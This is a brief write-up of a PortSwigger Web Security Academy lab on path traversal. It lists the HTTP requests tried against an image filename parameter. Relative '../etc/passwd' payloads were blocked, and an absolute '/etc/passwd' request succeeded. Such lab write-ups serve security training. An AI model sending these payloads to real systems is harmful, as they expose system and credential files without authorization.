> **Platform:** PortSwigger Web Security Academy  
> **Module:** Path Traversal
> **Lab:** File path traversal, traversal sequences blocked with absolute path bypass
> **Link:** https://portswigger.net/web-security/file-path-traversal/lab-absolute-path-bypass
> **Goal:** Exploit a path traversal vulnerability by using direct root bypass technique.
---

## Methodology
* Identified the possible vulnerable endponint 
```
GET /image?filename=17.jpg HTTP/2
```

* Tried simple parent directory path traversal
```
GET /image?filename=../etc/passwd HTTP/2
GET /image?filename=../../etc/passwd HTTP/2
GET /image?filename=../../../etc/passwd HTTP/2
GET /image?filename=../../../../etc/passwd HTTP/2
```
The server returned `400 Bad Request` for all the above.
![failed parent path traversal](images/1.png)

* I attempted direct root access to the file
```
GET /image?filename=/etc/passwd HTTP/2
```
Request returned `200 OK`
![Successful Path Traversal](images/2.png)
